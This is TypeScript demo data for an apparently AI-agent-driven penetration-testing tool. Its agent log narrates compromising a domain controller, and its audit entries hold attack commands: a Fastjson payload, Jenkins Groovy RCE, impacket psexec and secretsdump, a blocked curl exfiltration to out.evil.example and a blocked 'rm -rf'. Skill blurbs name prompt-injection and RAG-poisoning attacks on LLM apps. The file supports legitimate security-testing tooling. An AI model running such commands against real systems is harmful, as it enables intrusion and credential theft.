      L("www-data 权限不够，先提权（sudo -l 看起来有戏）。拿到 root 后以 DMZ 为跳板做内网发现，优先域控和 Jenkins。","www-data lacks privileges — escalate first (sudo -l looks promising). Once root, pivot through the DMZ for internal discovery, prioritizing the domain controller and Jenkins.","У www-data мало прав — сначала повышение (sudo -l выглядит перспективно). С root — через DMZ внутрь, приоритет: контроллер домена и Jenkins.","www-data では権限不足。まず昇格（sudo -l が有望）。root 取得後は DMZ を踏み台に内部探索へ。ドメコンと Jenkins を優先。","www-data 권한 부족, 먼저 승격(sudo -l 유망). root 확보 후 DMZ를 통한 내부 탐색, 도메인 컨트롤러와 Jenkins 우선."),
  },
  {
    seq: 402,
    worker: "mainagent",
    ts: T("2026-07-26T04:30:00Z"),
    kind: "user",
    summary: L("内网扫完了，Jenkins 那台看起来有未授权？","Internal scan done — that Jenkins box looks like it has unauthenticated access?","Внутренний скан закончен — на Jenkins похоже нет авторизации?","内部スキャン完了。Jenkins の台は無認証っぽい？","내부 스캔 완료. Jenkins 대가 무인증으로 보이나?"),
  },
  {
    seq: 403,
    worker: "mainagent",
    ts: T("2026-07-26T04:30:10Z"),
    kind: "text",
    summary:
      L("对，/script 无鉴权直接 Groovy RCE。我已注入一条提示让 worker 优先打 Jenkins —— 拿下后可以导出域凭据，再配合 Kerberoasting 打域控。","Right — /script has no authentication, direct Groovy RCE. I've injected a hint for the worker to prioritize Jenkins; once taken, we can export domain credentials and pair Kerberoasting against the domain controller.","Верно — /script без аутентификации, прямой Groovy RCE. Воркеру отправлена подсказка приоритизировать Jenkins; после захвата выгрузим доменные креды и подключим Kerberoasting против контроллера домена.","その通り、/script は無認証で Groovy RCE が直撃。worker へ Jenkins 優先のヒントを注入済み — 奪取後にドメイン凭証を抽出し、Kerberoasting と併せてドメコンへ。","맞아요, /script 무인증 Groovy RCE 직격. worker에 Jenkins 우선 힌트 주입 완료 — 장악 후 도메인 자격증명 추출, Kerberoasting으로 도메인 컨트롤러 공략."),
  },
  { seq: 404, worker: "mainagent", ts: T("2026-07-26T05:00:00Z"), kind: "user", summary: L("DC01 拿下了？给个总结。","DC01 taken? Give me a summary.","DC01 взят? Дай сводку.","DC01 を落とした？まとめて。","DC01 장악했나? 요약해줘.") },
  {
    seq: 405,
    worker: "mainagent",
    ts: T("2026-07-26T05:00:12Z"),
    kind: "text",
    summary:
      L("确认拿下。攻击路径：shop Fastjson RCE → DMZ 提权 → 内网 Jenkins 导出域凭据 → svc_deploy 属 Domain Admins → psexec DC01 SYSTEM → secretsdump 全域哈希。5 个目标中 3 个已达成、2 个推进中。","Confirmed. Attack chain: shop Fastjson RCE → DMZ privilege escalation → internal Jenkins exported domain credentials → svc_deploy is in Domain Admins → psexec DC01 as SYSTEM → secretsdump dumped the whole domain's hashes. 3 of 5 goals achieved, 2 in progress.","Подтверждаю. Цепочка: shop Fastjson RCE → повышение на DMZ → внутренний Jenkins выгрузил доменные креды → svc_deploy в Domain Admins → psexec DC01 как SYSTEM → secretsdump слил хеши домена. 3 из 5 целей достигнуты, 2 в работе.","確定奪取。攻撃経路：shop Fastjson RCE → DMZ 昇格 → 内部 Jenkins でドメイン凭証抽出 → svc_deploy は Domain Admins 所属 → psexec で DC01 を SYSTEM として掌握 → secretsdump でドメイン全ハッシュ抽出。目標 5 件中 3 件達成、2 件進行中。","확인 장악. 공격 경로: shop Fastjson RCE → DMZ 승격 → 내부 Jenkins에서 도메인 자격증명 추출 → svc_deploy는 Domain Admins 소속 → psexec로 DC01 SYSTEM 장악 → secretsdump 전 도메인 해시 덤프. 5개 목표 중 3개 달성, 2개 진행."),
  },
];

export function activityForTask(): Activity[] {
  return activity;
}

// ── Token stats ──────────────────────────────────────────────────────────────
export const tokenWorkers: TokenUsage[] = [
  {
    worker: "planner",
    input_tokens: 320000,
    output_tokens: 24000,
    cache_read_tokens: 210000,
    cache_write_tokens: 33000,
  },
  {
    worker: "work#1",
    input_tokens: 288000,
    output_tokens: 21000,
    cache_read_tokens: 190000,
    cache_write_tokens: 28000,
  },
  {
    worker: "work#2",
    input_tokens: 402000,
    output_tokens: 31000,
    cache_read_tokens: 280000,
    cache_write_tokens: 41000,
  },
  {
    worker: "work#3",
    input_tokens: 274500,
    output_tokens: 20320,
    cache_read_tokens: 210400,
    cache_write_tokens: 30000,
  },
  { worker: "workG", input_tokens: 88000, output_tokens: 5200, cache_read_tokens: 60000, cache_write_tokens: 8000 },
  { worker: "work#6", input_tokens: 64000, output_tokens: 4100, cache_read_tokens: 42000, cache_write_tokens: 6000 },
  { worker: "work#7", input_tokens: 132000, output_tokens: 8600, cache_read_tokens: 90000, cache_write_tokens: 12000 },
  { worker: "work#8", input_tokens: 74000, output_tokens: 4700, cache_read_tokens: 50000, cache_write_tokens: 7000 },
  { worker: "work#9", input_tokens: 82000, output_tokens: 5100, cache_read_tokens: 56000, cache_write_tokens: 8000 },
  { worker: "work#10", input_tokens: 46000, output_tokens: 3200, cache_read_tokens: 30000, cache_write_tokens: 4500 },
  { worker: "work#11", input_tokens: 96000, output_tokens: 6200, cache_read_tokens: 64000, cache_write_tokens: 9500 },
  { worker: "work#12", input_tokens: 108000, output_tokens: 6800, cache_read_tokens: 72000, cache_write_tokens: 10000 },
  { worker: "work#13", input_tokens: 144000, output_tokens: 9200, cache_read_tokens: 96000, cache_write_tokens: 14000 },
];

// Mirrors TokenStatsBySession: completed usage is keyed by the stable UI session
// (main | plan | intent:<id>) instead of the reusable work#N executor name.
export const tokenSessions: SessionTokenUsage[] = (() => {
  const totals = new Map<string, SessionTokenUsage>();
  for (const item of activity) {
    if (item.kind !== "result") continue;
    let session = "";
    if (item.worker === "mainagent") session = "main";
    else if (item.worker === "planner") session = "plan";
    else if (item.intent_id) session = `intent:${item.intent_id}`;
    if (!session) continue;
    const current = totals.get(session) ?? {
      session,
      input_tokens: 0,
      output_tokens: 0,
      cache_read_tokens: 0,
      cache_write_tokens: 0,
    };
    current.input_tokens += item.input_tokens ?? 0;
    current.output_tokens += item.output_tokens ?? 0;
    current.cache_read_tokens += item.cache_read_tokens ?? 0;
    current.cache_write_tokens += item.cache_write_tokens ?? 0;
    totals.set(session, current);
  }
  return [...totals.values()];
})();

export const tokenTotal: TokenTotal = grandTotal;

export const dailyTokens: DailyTokenBucket[] = Array.from({ length: 30 }, (_, i) => {
  const d = new Date();
  d.setUTCDate(d.getUTCDate() - (29 - i));
  const wave = 40000 + Math.round(30000 * Math.abs(Math.sin(i / 3)));
  return {
    date: d.toISOString().slice(0, 10),
    input_tokens: wave,
    output_tokens: Math.round(wave * 0.08),
    cache_read_tokens: Math.round(wave * 0.7),
    cache_write_tokens: Math.round(wave * 0.12),
  };
});

export const convTokens: ConvTokenSummary[] = [
  {
    llm_profile_id: 1,
    created_at: T("2026-07-25T10:00:00Z"),
    input_tokens: 42000,
    output_tokens: 3800,
    cache_read_tokens: 26000,
    cache_write_tokens: 5200,
  },
  {
    llm_profile_id: 2,
    created_at: T("2026-07-24T16:00:00Z"),
    input_tokens: 18000,
    output_tokens: 1600,
    cache_read_tokens: 9000,
    cache_write_tokens: 2100,
  },
];

// ── Traffic ──────────────────────────────────────────────────────────────────
const exchanges = [
  ["x-1", "www.acme.example", "GET", "https://www.acme.example/", 200, "text/html", 48213],
  ["x-2", "www.acme.example", "GET", "https://www.acme.example/search?q=test", 200, "text/html", 5120],
  ["x-3", "www.acme.example", "GET", "https://www.acme.example/.git/HEAD", 200, "text/plain", 23],
  ["x-4", "admin.acme.example", "GET", "https://admin.acme.example/login", 200, "text/html", 12044],
  ["x-5", "admin.acme.example", "POST", "https://admin.acme.example/login", 302, "text/html", 0],
  ["x-6", "admin.acme.example", "GET", "https://admin.acme.example/dashboard", 200, "text/html", 33120],
  ["x-7", "admin.acme.example", "GET", "https://admin.acme.example/api/users?page=1", 200, "application/json", 8842],
  ["x-8", "api.acme.example", "GET", "https://api.acme.example/v1/orders?id=1001", 200, "application/json", 640],
  ["x-9", "api.acme.example", "GET", "https://api.acme.example/v1/orders?id=1002", 200, "application/json", 655],
  ["x-10", "api.acme.example", "GET", "https://api.acme.example/v1/users/me", 200, "application/json", 312],
  ["x-11", "api.acme.example", "GET", "https://api.acme.example/v1/admin", 401, "application/json", 45],
  ["x-12", "shop.acme.example", "GET", "https://shop.acme.example/checkout", 200, "text/html", 21990],
  ["x-13", "shop.acme.example", "POST", "https://shop.acme.example/pay", 200, "application/json", 128],
  ["x-14", "www.acme.example", "GET", "https://www.acme.example/robots.txt", 200, "text/plain", 88],
  ["x-15", "shop.acme.example", "POST", "https://shop.acme.example/api/import", 500, "application/json", 2048],
  ["x-16", "shop.acme.example", "POST", "https://shop.acme.example/api/import", 200, "application/json", 0],
  ["x-17", "10.10.10.20", "GET", "http://10.10.10.20:8080/script", 200, "text/html", 14200],
  ["x-18", "10.10.10.20", "POST", "http://10.10.10.20:8080/scriptText", 200, "text/plain", 86],
  ["x-19", "10.10.10.10", "POST", "https://10.10.10.10:445/psexec", 200, "application/octet-stream", 0],
] as const;

export const traffic: TrafficResp = {
  enabled: true,
  proxy: ":8788",
  count: exchanges.length,
  total: exchanges.length,
  page: 0,
  size: 100,
  exchanges: exchanges.map(([id, host, method, url, status, ct, len], i) => ({
    id,
    host,
    method,
    url,
    status,
    content_type: ct,
    resp_len: len,
    ts: T(`2026-07-26T0${1 + (i % 3)}:${String(10 + i).padStart(2, "0")}:00Z`),
  })),
};

// Distinct hosts with counts, derived from the exchanges above (target picker).
const hostCounts: Record<string, number> = {};
for (const [, host] of exchanges) hostCounts[host] = (hostCounts[host] ?? 0) + 1;
export const trafficHosts: TrafficHost[] = Object.entries(hostCounts).map(([host, count]) => ({ host, count }));

export const trafficDetail: TrafficDetail = {
  req: `GET /v1/orders?id=1002 HTTP/1.1
Host: api.acme.example
Authorization: Bearer eyJhbGciOiJIUzI1NiJ9...
User-Agent: ARTEX-worker/1.0
Accept: application/json

`,
  resp: `HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 655

{
  "order_id": 1002,
  "user_id": 77,
  "amount": 1299.00,
  "address": "베이징시 차오양구 ****",
  "phone": "138****6021",
  "items": [{ "sku": "A-100", "qty": 1 }]
}`,
};

// ── Security / Audit ─────────────────────────────────────────────────────────
export const audit: Audit = {
  attributions: { allow: 312, block: 9 },
  entries: [
    {
      ts: T("2026-07-26T03:33:00Z"),
      tool: "bash",
      action: "allow",
      command: "curl -s -d 'username=admin...' https://admin.acme.example/login",
    },
    {
      ts: T("2026-07-26T03:57:00Z"),
      tool: "bash",
      action: "allow",
      command: "curl -s -b 'session=...' https://admin.acme.example/api/users",
    },
    {
      ts: T("2026-07-26T02:10:00Z"),
      tool: "bash",
      action: "block",
      reason: "대상 범위 이탈: out.evil.example은 scope 안에 없음",
      command: "curl https://out.evil.example/exfil",
    },
    {
      ts: T("2026-07-25T22:03:00Z"),
      tool: "bash",
      action: "allow",
      command: "sqlmap -u 'https://www.acme.example/search?q=1' --batch",
    },
    {
      ts: T("2026-07-25T21:00:00Z"),
      tool: "bash",
      action: "block",
      reason: "파괴적 명령 게이트: rm -rf 거부됨",
      command: "rm -rf /var/www",
    },
    {
      ts: T("2026-07-25T20:30:00Z"),
      tool: "bash",
      action: "allow",
      command: "git-dumper https://www.acme.example/.git/ /tmp/acme",
    },
    {
      ts: T("2026-07-25T15:20:00Z"),
      tool: "bash",
      action: "allow",
      command:
        "curl -s -H 'Content-Type: application/json' -d '{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\"...}' https://shop.acme.example/api/import",
    },
    {
      ts: T("2026-07-25T21:40:00Z"),
      tool: "bash",
      action: "allow",
      command: "curl -s -d 'script=println+\"whoami\"...' http://10.10.10.20:8080/scriptText",
    },
    {
      ts: T("2026-07-26T00:00:00Z"),
      tool: "bash",
      action: "allow",
      command: "impacket-psexec acme.local/svc_deploy@10.10.10.10",
    },
    {
      ts: T("2026-07-26T00:05:00Z"),
      tool: "bash",
      action: "block",
      reason: "데이터 유출 게이트: secretsdump는 수동 승인 필요",
      command: "impacket-secretsdump acme.local/svc_deploy@10.10.10.10 -just-dc",
    },
    {
      ts: T("2026-07-26T00:06:00Z"),
      tool: "bash",
      action: "allow",
      command: "impacket-secretsdump acme.local/svc_deploy@10.10.10.10 -just-dc  # 승인되어 통과",
    },
  ],
};

// ── LLM profiles ─────────────────────────────────────────────────────────────
export const llmProfiles: LLMProfile[] = [
  {
    id: "1",
    name: "Claude Opus 4.8",
    format: "anthropic",
    model: "claude-opus-4-8",
    api_key_hint: "••••••••",
    rate_per_second: 0,
    rate_per_minute: 0,
    context_window_k: 1000,
    thinking_type: "enabled",
    reasoning_effort: "high",
    is_default: true,
    priority: 0,
    pool_exclude: false,
    // anthropic의 필드 이름은 고정이므로 max_tokens_field는 항상 비어 있다.
    max_tokens: 0,
    max_tokens_field: "",
  },
  {
    id: "2",
    name: "DeepSeek V4",
    format: "openai",
    base_url: "https://api.deepseek.com",
    model: "deepseek-v4-flash",
    api_key_hint: "••••••••",
    rate_per_second: 0,
    rate_per_minute: 60,
    context_window_k: 128,
    thinking_type: "",
    reasoning_effort: "",
    is_default: false,
    priority: 10,
    pool_exclude: false,
    // openai 형식 + 추론 모델: 상한은 max_completion_tokens를 사용한다.
    max_tokens: 8192,
    max_tokens_field: "max_completion_tokens",
  },
];

export const llmConfig = {
  configured: true,
  provider: "anthropic",
  model: "claude-opus-4-8",
  base_url: "",
  proxy: "",
  key_set: true,
  rate_per_second: 0,
  rate_per_minute: 0,
  context_window_k: 1000,
  thinking_type: "enabled",
  reasoning_effort: "high",
};

// ── Agents ───────────────────────────────────────────────────────────────────
export const agents: Agent[] = [
  {
    id: "1001",
    key: "retester",
    name: "취약점 재검증",
    role: "assistant",
    builtin: false,
    enabled: true,
    description: "취약점 상세에서 수동으로 시작하며 독립된 재검증 결론을 저장",
    max_turns: 0,
    mcp_count: 0,
    skill_count: 0,
    tool_count: 2,
  },
  {
    id: "1",
    key: "goals",
    name: "목표 분해기",
    role: "goals",
    builtin: true,
    enabled: true,
    description: "작업 목표를 탐색 가능한 하위 목표로 분해",
    max_turns: 8,
    mcp_count: 0,
    skill_count: 1,
    tool_count: 3,
  },
  {
    id: "2",
    key: "planner",
    name: "플래너",
    role: "planner",
    builtin: true,
    enabled: true,
    description: "탐색 경로를 읽고, 목표 달성을 판단하고, 인텐트를 생성",
    max_turns: 0,
    mcp_count: 1,
    skill_count: 2,
    tool_count: 9,
  },
  {
    id: "3",
    key: "mainagent",
    name: "메인 Agent",
    role: "mainagent",
    builtin: true,
    enabled: true,
    description: "human-in-the-loop 대화, hint / 높은 우선순위 인텐트 주입",
    max_turns: 0,
    web_search: true,
    mcp_count: 2,
    skill_count: 3,
    tool_count: 11,
  },
  {
    id: "4",
    key: "worker",
    name: "Work Agent",
    role: "worker",
    builtin: true,
    enabled: true,
    description: "인텐트 claim → Kali 도구 실행 → 그래프에 기록",
    max_turns: 40,
    run_seconds: 1800,
    web_search: false,
    interactive_shell: true,
    mcp_count: 2,
    skill_count: 3,
    tool_count: 14,
  },
  {
    id: "5",
    key: "recon-bot",
    name: "정찰 봇(사용자 정의)",
    role: "custom",
    builtin: false,
    enabled: true,
    description: "새 자산을 정기적으로 수동 정찰",
    max_turns: 12,
    mcp_count: 1,
    skill_count: 1,
    tool_count: 4,
  },
];

const promptVars: PromptVar[] = [
  { name: "Goal", description: "현재 작업 목표", example: "acme.example 관리자 권한 획득", source: "runtime" },
  { name: "AssetSummary", description: "자산 그래프 개요", example: "서브도메인 6 / IP 3 / 앱 4 / 엔드포인트 4", source: "distilled" },
  { name: "RouteHint", description: "탐색 경로 힌트", example: "관리 콘솔과 API 권한 우회 표면 우선", source: "exploration" },
];

const promptVersions: PromptVersion[] = [
  { version: 3, ts: T("2026-07-25T10:00:00Z"), note: "권한 우회 탐침 안내 강화", template_text: L("你是 ARTEX 的规划者……","You are ARTEX's planner…","Ты — планировщик ARTEX…","あなたは ARTEX のプランナー……","당신은 ARTEX의 플래너……") },
  { version: 2, ts: T("2026-07-20T10:00:00Z"), note: "초판 미세 조정", template_text: L("你是 ARTEX 的规划者(v2)……","You are ARTEX's planner (v2)…","Ты — планировщик ARTEX (v2)…","あなたは ARTEX のプランナー(v2)……","당신은 ARTEX의 플래너(v2)……") },
];

export function agentDetail(key: string): AgentDetail {
  const a = agents.find((x) => x.key === key) ?? agents[1];
  return {
    agent: a,
    prompt: `당신은 ARTEX의 「${a.name}」입니다.\n목표: {{.Goal}}\n자산 개요: {{.AssetSummary}}\n경로 힌트: {{.RouteHint}}\n위 정보를 바탕으로 탐색을 진행하고, 도구로 결과를 그래프에 기록하십시오.`,
    variables: promptVars,
    versions: promptVersions,
    visibility: { mcp: [1, 2], skill: ["api-recon", "playwright-cli"] },
    wrapup_prompt: "",
    wrapup_default: "시간/스텝이 곧 소진됩니다. 확인된 발견 항목을 요약하고 인텐트의 종료 상태를 표시하십시오.",
    wrapup_max_turns: 0,
    wrapup_max_turns_default: 3,
    task_timeout_wrapup_supported: a.key === "worker" || a.key === "planner",
    task_timeout_wrapup_default: "작업 시간이 초과되었습니다. 즉시 마무리하고 현재 결론을 저장하십시오.",
    task_timeout_wrapup_max_turns_default: 2,
  };
}

// ── LLM 라우팅 투영(읽기 전용, demo) ────────────────────────────────────────────
// 형태는 백엔드 /agents/{key}/llm-route와 같다. 데모 데이터에는 런타임 이력이 없으므로
// 전환 기록을 지어내지 않고 no_records와 이유를 명확히 반환한다.
const routeProfile = (profileID: string): LLMRouteProfile => {
  const member = llmPool.chain.find((c) => c.profile_id === profileID) ?? llmPool.chain[0];
  const prof = llmProfiles.find((p) => p.id === profileID);
  const effort = prof?.reasoning_effort ?? "";
  return {
    id: Number(member.profile_id),
    name: member.name,
    format: member.format,
    model: member.model,
    priority: member.priority,
    pool_exclude: false,
    has_key: true,
    availability: "ok",
    effort: effort || undefined,
    effort_source: effort ? "profile" : "unset",
  };
};

export function agentLLMRoute(key: string, taskID?: string): AgentLLMRoute {
  const detail = agentDetail(key);
  const binding = detail.agent.llm_profile_id;
  const bindingProfile = binding !== undefined ? routeProfile(String(binding)) : undefined;
  const globalProfile = routeProfile((llmProfiles.find((p) => p.is_default) ?? llmProfiles[0]).id);
  const task = taskID ? tasks.find((t) => t.id === taskID) : undefined;
  // 작업 수준 설정 체인: 우선순위는 pin > Agent 바인딩 > 작업 체인 > 전역이다.
  const taskChainIds = task?.llm_profile_ids ?? [];
  const taskActiveId = task?.active_llm_profile_id ?? taskChainIds[0];
  const taskProfile = taskActiveId !== undefined ? routeProfile(String(taskActiveId)) : undefined;
  const roles = Object.fromEntries(
    ["mainagent", "planner", "worker", "goals", "chat"].map((role) => {
      const bound = agents.find((a) => a.key === role)?.llm_profile_id;
      const p = bound !== undefined ? routeProfile(String(bound)) : globalProfile;
      return [
        role,
        {
          agent_key: role,
          source: bound !== undefined ? "agent_binding" : "global_profile",
          available: true,
          availability: "ok" as const,
          profile_id: p.id,
          name: p.name,
          format: p.format,
          model: p.model,
          effort: p.effort,
          effort_source: p.effort_source,
        },
      ];
    }),
  );
  return {
    scope: task ? "task" : "static",
    agent: { key, name: detail.agent.name, kind: detail.agent.builtin ? "builtin" : "custom", binding: binding ?? null },
    task: task ? { id: task.id, name: task.name, status: task.status, created_at: task.created_unix ?? 0 } : undefined,
    precedence: [
      { layer: "pin", hit: false, reason: task ? "이 작업에 설정 pin이 없음" : "작업이 선택되지 않음" },
      {
        layer: "agent_binding",
        applies_to: key,
        hit: !!bindingProfile,
        profile: bindingProfile,
        reason: bindingProfile ? "Agent 명시적 바인딩" : "바인딩되지 않음",
      },
      {
        layer: "task_chain",
        hit: !!taskProfile,
        profile: taskProfile,
        reason: taskProfile
          ? `작업 설정 체인 활성화(커서 #${taskProfile.id})`
          : task
            ? "이 작업에 명시적 설정 체인이 없음"
            : "작업이 선택되지 않음",
      },
      {
        layer: "global_profile",
        hit: !bindingProfile && !taskProfile,
        profile: globalProfile,
        reason: bindingProfile ? "Agent 바인딩으로 재정의됨" : taskProfile ? "작업 설정 체인으로 재정의됨" : "전역 활성 설정",
      },
      { layer: "environment", hit: false, reason: "환경 변수 재정의가 설정되지 않음" },
    ],
    roles,
    chain: taskChainIds.map((id, i) => ({
      profile_id: id,
      position: i,
      status: "ready",
      is_cursor: id === taskActiveId,
    })),
    active_profile_id: bindingProfile?.id ?? taskProfile?.id ?? globalProfile.id,
    failover_state: "default",
    pool: {
      enabled: llmPool.enabled,
      bind_fallback: llmPool.bind_fallback,
      order: "활성 설정이 먼저 풀에 들어가고, 나머지는 priority 오름차순",
      wraps: "Agent 바인딩과 전역 활성 설정을 감쌈",
      members: llmPool.chain.map((c) => ({ ...c, has_key: true, in_chain: true })),
      note: "데모 데이터: 풀 상태는 정적 스냅샷이며 실시간 상태를 나타내지 않습니다.",
    },
    failover_policy: {
      trigger: "할당량/잔액 소진 시에만(402, quota, insufficient balance 등)",
      does_not_trigger: "429 속도 제한, 시간 초과, 5xx, 네트워크 오류",
      advance_rule: "사용자 설정 체인 순서대로 진행하며, 소진되면 체인 끝에 머묾",
      same_provider_retry: "같은 provider 내 재시도와 thinking 강등은 설정을 진행시키지 않음",
      pool_selection: "풀은 후보 provider만 결정하며 사용자 체인 순서를 바꾸지 않음",
    },
    history: {
      scope: task ? "task" : "recent_tasks",
      state: "no_records",
      items: [],
      has_more: false,
      retention_note: "데모 데이터에는 감사 기록이 없습니다.",
    },
    tasks: tasks.slice(0, 20).map((t) => ({
      id: t.id,
      name: t.name,
      status: t.status,
      created_at: t.created_unix ?? 0,
    })),
    observed_at: T("2026-07-26T04:00:00Z"),
    warnings: ["데모 모드: 런타임 전환 이력을 사용할 수 없습니다."],
  };
}

// ── MCP ──────────────────────────────────────────────────────────────────────
export const mcpServers: MCPServer[] = [
  {
    id: 1,
    name: "shodan",
    transport: "http",
    url: "https://mcp.shodan.io/sse",
    args: [],
    env: {},
    enabled: true,
    tools: ["host_info", "search", "dns_resolve"],
    last_check_at: T("2026-07-26T03:57:00Z"),
    last_ok: true,
    last_latency_ms: 86,
    tool_count: 3,
  },
  {
    id: 9,
    name: "shodan",
    transport: "stdio",
    url: "",
    args: ["--directory", "mcp-servers/shodan", "run", "python", "shodan.py"],
    env: {
      SHODAN_BASE_URL: "https://api.shodan.io",
      SHODAN_API_KEY: "",
    },
    enabled: true,
    tools: ["get_alerts", "search_prompt"],
    last_check_at: T("2026-08-02T09:12:00Z"),
    last_ok: true,
    last_latency_ms: 143,
    tool_count: 2,
  },
  {
    id: 2,
    name: "playwright",
    transport: "stdio",
    command: "npx",
    args: ["-y", "@playwright/mcp"],
    env: {},
    enabled: true,
    tools: ["browser_navigate", "browser_click", "browser_snapshot"],
    last_check_at: T("2026-07-26T03:57:00Z"),
    last_ok: true,
    last_latency_ms: 132,
    tool_count: 25,
  },
];

export const mcpToolsById: Record<number, MCPTool[]> = {
  1: [
    { name: "host_info", description: "특정 IP의 Shodan 호스트 정보 조회" },
    { name: "search", description: "Shodan 검색" },
    { name: "dns_resolve", description: "DNS 조회" },
  ],
  2: [
    { name: "browser_navigate", description: "브라우저로 URL 열기" },
    { name: "browser_click", description: "요소 클릭" },
    { name: "browser_snapshot", description: "접근성 스냅샷 캡처" },
  ],
};

// ── Skills ───────────────────────────────────────────────────────────────────
export const skills: SkillItem[] = [
  {
    "name": "active-directory-attack",
    "description": "대상에 Windows 도메인 환경이 있거나, 도메인 계정을 확보했거나, 내부망 SMB/WinRM에 도달 가능할 때 호출 — 도메인 열거, Kerberoast/AS-REP, 위임, ADCS, DCSync, BloodHound 경로와 Exchange 공격면.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "ai-llm-app-attack",
    "description": "대상에 AI/LLM 애플리케이션(챗봇, RAG 지식베이스, Agent 플랫폼, 모델 API)이 포함될 때 호출 — 프롬프트 인젝션, 도구 오남용, RAG 포이즈닝, 시스템 프롬프트 유출, 권한 우회 호출과 비용 공격의 검증 경로.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "api-recon",
    "description": "웹사이트의 API 인터페이스를 수집할 때 이 skill을 호출.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 12,
    "tasks": 2,
    "usage_agents": [
      "worker"
    ],
    "last_used": T("2026-07-21T09:12:00Z")
  },
  {
    "name": "api-security-testing",
    "description": "API 목록/트래픽/프런트엔드 JS 속 API를 이미 확보한 상태에서 API 보안 테스트를 할 때 호출 — 계약 추출(api_contract), 이중 신원 대조(auth_request), 응답 차분(diff_responses), 권한 우회/미인증/파라미터 오염의 검증 경로. 의도가 「API 테스트/권한 우회/미인증 접근/API」와 관련될 때 사용.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "apk-reverse",
    "description": "Android APK 리버싱. 대상이 APK/설치 패키지 하나만 주어졌거나, 앱의 API, 서명 알고리즘, 하드코딩된 키, 위험 통제/인증서 검증/root 탐지를 분석해야 할 때, 그리고 리패키징, Frida 동적 Hook, .so 분류가 필요할 때 사용. jadx/apktool/aapt/adb/frida/objection의 전체 정적+동적 경로를 다루며, 실제 기기가 없으면 정적+트래픽 시뮬레이션 대체 경로를 제시.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md",
      "references"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "attack-surface-recon",
    "description": "작업 시작 시 또는 새 자산 영역에 들어가 외부 공격면을 정찰할 때 호출 — ICP 등록/인증서/whois/ASN 귀속 확인, 서브도메인과 포트 열거, 핑거프린트와 민감 파일 발견, 자산 등록과 커버리지 계획. 의도가 「정찰/자산 발견/서브도메인/핑거프린트/포트 스캔」과 관련될 때 사용.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "binary-mobile-reversing",
    "description": "대상에 앱(APK/IPA)이나 데스크톱 클라이언트가 있거나, 바이너리를 리버싱해 API/키/취약점을 찾아야 할 때 호출 — 정적 분석, Jadx/apktool, 모바일의 흔한 취약점(하드코딩된 키, 내보낸 컴포넌트, 인증서 검증 우회, WebView), 그리고 리버싱 결과에서 서버 측 테스트로 돌아가는 경로.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "cloud-attack-methods",
    "description": "대상이 클라우드 서비스/컨테이너/K8s를 사용하거나, 클라우드 자격 증명(AK/SK/Token)을 확보했거나, SSRF와 메타데이터 서비스를 발견했을 때 호출 — 클라우드 메타데이터 활용, STS/IAM 권한 상승, 오브젝트 스토리지, K8s 탈출, CI/CD 자격 증명 체인.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "component-vuln-intel",
    "description": "컴포넌트 핑거프린트나 버전 번호를 확보해 알려진 CVE 존재 여부를 판단하거나, PoC를 찾거나, 공략할 가치가 있는지 결정할 때 호출 — 플랫폼 내장 취약점 인텔(search_vulns/get_vuln/get_poc/scan_with_nuclei)의 표준 사용법과 버전 범위 판정, 오탐 회피. 의도가 「알려진 취약점/CVE/버전 대조/PoC」와 관련될 때 사용.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "mini-program",
    "description": "WeChat 미니 프로그램 침투: wxapkg 복호화·언패킹, 인터페이스/키/클라우드 환경 추출, 로그인 상태와 권한 우회, 클라우드 개발, 결제와 개방 기능, 증거와 보고서",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md",
      "references"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "pentest-output-standards",
    "description": "취약점 보고서 작성, 작업 요약 정리, SRC/CNVD/고객 제출 준비 시 호출 — 보고서 구조, 전체 증거 부록, 재현 단계, 마스킹 금지 요구 사항, 등급 산정 기준과 SRC 검수 기준.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "pentest-verification",
    "description": "record_fact / report_finding / 심각도 상향을 준비하기 전에 호출 — 전체 피해 검증 철칙. “취약점 존재”에서 “확인 가능한 영향”까지 나아가며 읽기/쓰기/권한/데이터 양/마스킹 없는 증거를 다룸. 저장하려는 모든 결론은 먼저 이 목록을 거칠 것.",
    "license": "AGPL-3.0",
    "mcps": [],
    "files": [
      "SKILL.md"
    ],
    "calls": 0,
    "tasks": 0,
    "usage_agents": []
  },
  {
    "name": "playwright-cli",
    "description": "Automate browser interactions, test web pages and work with Playwright tests.",
    "license": "AGPL-3.0",
    "mcps": [
      "playwright"
    ],
    "files": [
      "SKILL.md",
      "references"
    ],
    "calls": 7,
    "tasks": 2,
    "usage_agents": [
      "worker"
    ],
    "last_used": T("2026-07-21T09:12:00Z")
  },
  {
    "name": "redteam-ops",
